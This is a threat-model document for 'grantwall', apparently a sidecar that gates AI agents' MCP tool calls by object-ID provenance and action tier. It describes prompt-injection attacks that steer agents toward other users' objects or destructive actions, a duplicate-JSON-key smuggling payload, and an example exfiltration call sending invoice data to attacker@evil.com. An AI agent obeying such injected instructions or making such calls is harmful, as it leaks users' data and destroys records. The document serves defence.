# Threat Model & Scope Boundaries (`THREAT_MODEL.md`)

`grantwall` enforces **deterministic object-ID provenance and action-tier gating** on MCP JSON-RPC 2.0 tool calls (`tools/list` and `tools/call`). It is intentionally narrow and complements—rather than replaces—your MCP gateway, backend authorization, and egress controls.

---

## 1. Assets & Security Goals

1. **Object-ID Provenance (Session Grounding):**
   - Prevent an AI agent from passing an object identifier (`invoice_id`, `order_id`, `ticket_id`, MCP state handle) into a tool unless that identifier was legitimately minted by a `TrustedProducer` tool (or explicitly approved/seeded) for the active `(tenant, user, session)` and current revocation epoch.
2. **Action-Tier Separation (Read ≠ Destructive):**
   - Ensure read visibility of an object ID (e.g., via `list_*` or `get_*`) does not silently unlock `Write` or `Destructive` mutations (`refund_*`, `delete_*`) without explicit approval (`FLAG_WRITE_APPROVED` / `FLAG_DESTRUCTIVE_APPROVED`).
3. **Wire Handle Isolation (Optional Aliasing):**
   - In `SessionShort` (`inv_1`) or `StatelessSiv` (`cap1_...`) alias modes, keep raw upstream identifiers out of LLM context and bind handles to `(scope, principal, session, resource_type, epoch)` so cross-user or cross-session replay fails closed (`InvalidCapabilityAlias`).
4. **JSON Parser Consistency:**
   - Reject duplicate JSON object keys (`CanonicalViolation`) before forwarding so downstream parsers cannot disagree on which ID parameter takes precedence.

---

## 2. Trust Boundaries & Assumptions

| Component | Trust Assumption | Failure / Misconfiguration Impact |
|---|---|---|
| **Host MCP Gateway** (`Envoy` / `Agent Router`, `agentgateway`, `Obot`, `ContextForge`) | Performs OIDC/JWT signature verification, TLS termination, and injects verified `x-verified-user`, `x-verified-tenant`, `x-verified-role`, and session headers (when `TRUST_GATEWAY_HEADERS=true`). | If `TRUST_GATEWAY_HEADERS=true` is exposed directly to untrusted clients without a stripping ingress gateway, callers can spoof principal headers. Keep `grantwall` on loopback/private sidecar network. |
| **`TokenAuthority` (BLAKE3 HMAC)** | Local-dev and test-only bearer credential verifier. Does **not** verify third-party OIDC/JWT signatures. | Never expose local-dev `TokenAuthority` as internet-facing authN. |
| **MCP Tool Trust Tags** | Tools marked `TrustedProducer` are assumed not to return another tenant's data unless that tenant owns it. Tools marked `UntrustedContent` (`openWorldHint: true` or configured via `MCP_UNTRUSTED_TOOLS`) never mint grants and mark observed IDs as tainted. | Misclassifying an untrusted source (e.g. a custom email/RAG tool without `openWorldHint: true`) as `TrustedProducer` allows that tool's output to mint grants. Use explicit tool overrides in production. |
| **Master Key (`GRANTWALL_MASTER_KEY` / `MASTER_KEY`)** | Loaded from env or generated ephemerally from `/dev/urandom` at startup for BLAKE3 grant ledger keys and `AES-256-SIV` wire tokens. | Compromise allows forging `cap1_...` wire tokens (not bypassing `MokaGrantStore` unless the key is shared). |

---

## 3. Attacks In Scope (Stopped Deterministically)

1. **Indirect Prompt-Injection Object Targeting (`TaintedUntrustedId`):**
   - Attacker embeds a target identifier (`inv_bob_999`) in an untrusted email, web page, or retrieved document. Even if the active user/agent holds broad RBAC/RLS permissions (e.g., a support admin), `grantwall` blocks the tool call because the ID was introduced by an `UntrustedContent` tool rather than a trusted producer in the session.
2. **Blind / Ungrounded Object Probing (`MissingGrant`):**
   - Agent guesses or fabricates an ID not previously returned in the session (when no explicit approval/seed exists).
3. **Read-to-Destructive Escalation (`ActionTierEscalation`):**
   - Prompt injection instructs the agent to mutate or delete an object ID that the agent legitimately read earlier in the conversation (`inv_1`). Blocked unless explicitly approved via `approve_action` / `/__admin/mcp/approve`.
4. **State-Handle Hijacking & Alias Replay (`InvalidCapabilityAlias`):**
   - Another user or revoked session replays `inv_1` or a `cap1_...` token.
5. **Duplicate-Key Parameter Smuggling (`CanonicalViolation`):**
   - Request payload includes duplicate JSON keys (`{"invoice_id": "inv_1", "invoice_id": "inv_bob_999"}`).

---

## 4. Explicit Non-Goals (Not Stopped by `grantwall`)

1. **Data Exfiltration of Already-Authorized Objects:**
   - If the agent legitimately reads Alice's `inv_1` and a prompt injection persuades the LLM to copy the *contents* (amounts, PII, secrets) of `inv_1` into an external tool argument (`send_email(to="attacker@evil.com", body="...")`), **`grantwall` does not stop this**. Egress/data-flow rules, DLP, or domain allowlists in the host gateway are required for exfiltration defense.
2. **Abuse of Explicitly Approved Actions on Legitimate Session Objects:**
   - Once a principal holds `Write` or `Destructive` approval on `inv_1`, `grantwall` permits calls to tools at that tier for `inv_1`.
3. **Text-Only Social Engineering / Instruction Hijacking Without Unseen IDs:**
   - Prompts that mislead the model without referencing an ungrounded ID or escalating an action tier (e.g. biased summarization) are outside scope.
4. **Control-Plane Isolation:**
   - `/__admin/*` endpoints currently share the HTTP listener in the reference sidecar; do not expose `/__admin/*` publicly without network isolation or gateway routing rules.

---

## 5. Structured JSON vs. Heuristic Prose Extraction

- **Deterministic Mode (`strict_structured_ids = true`):**
  - Extracts and rewrites IDs **only** from structured JSON (`result.structuredContent` and JSON-serialized payloads inside `result.content[].text`), matching schema-discovered or positive ID field names (`id`, `*_id`, `uuid`, etc.).
  - Recommended for production deployments where tool outputs use `structuredContent` or JSON payloads.
- **Compatibility Mode (`strict_structured_ids = false`, default):**
  - Also applies heuristic token scanning (`extract_prose_ids`) and substring replacement on plain-text `content[].text` blocks.
  - Best-effort only: unusually formatted prose identifiers may be missed or false-matched in free-form text, so deterministic guarantees apply strictly to structured JSON payloads.
